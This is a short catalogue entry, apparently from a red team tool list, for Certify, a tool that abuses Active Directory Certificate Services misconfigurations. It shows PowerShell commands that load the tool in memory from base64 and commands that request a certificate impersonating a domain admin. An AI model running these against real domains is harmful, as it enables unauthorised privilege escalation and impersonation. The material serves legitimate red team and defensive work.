---
name: "Certify"
url: "https://github.com/GhostPack/Certify"
tagline: "Active directory privilege escalation"
order: 5
added: 2022-12-30
---

Certify is a C# tool to enumerate and abuse misconfigurations in Active Directory Certificate Services (AD CS).

Certify is designed to be used in conjunction with other red team tools and techniques, such as Mimikatz and PowerShell, to enable red teamers to perform various types of attacks, including man-in-the-middle attacks, impersonation attacks, and privilege escalation attacks.

**Key features of Certify:**
 
- Certificate creation
- Certificate signing
- Certificate import
- Certificate trust modification

**Install: (Compile)** 

Certify is compatible with [Visual Studio 2019 Community Edition](https://visualstudio.microsoft.com/vs/community/). Open the Certify project [.sln](https://github.com/GhostPack/Certify), choose "Release", and build.

**Install: (Running Certify Through PowerShell)** 

If you want to run Certify in-memory through a PowerShell wrapper, first compile the Certify and base64-encode the resulting assembly:

```bash
[Convert]::ToBase64String([IO.File]::ReadAllBytes("C:\Temp\Certify.exe")) | Out-File -Encoding ASCII C:\Temp\Certify.txt
```

Certify can then be loaded in a PowerShell script with the following (where "aa..." is replaced with the base64-encoded Certify assembly string):

```
$CertifyAssembly = [System.Reflection.Assembly]::Load([Convert]::FromBase64String("aa..."))
```

The Main() method and any arguments can then be invoked as follows:

```
[Certify.Program]::Main("find /vulnerable".Split())
```

Full compile instructions can be found [here](https://github.com/GhostPack/Certify#compile-instructions).

**Usage:** 

```bash
# See if there are any vulnerable templates
Certify.exe find /vulnerable

# Request a new certificate for a template/CA, specifying a DA localadmin as the alternate principal
Certify.exe request /ca:dc.theshire.local\theshire-DC-CA /template:VulnTemplate /altname:localadmin
```

Full example walkthrough can be found [here](https://github.com/GhostPack/Certify#example-walkthrough).

![image](https://user-images.githubusercontent.com/100603074/210088651-28899ba5-cbbd-4b03-8000-068fd401476d.png)
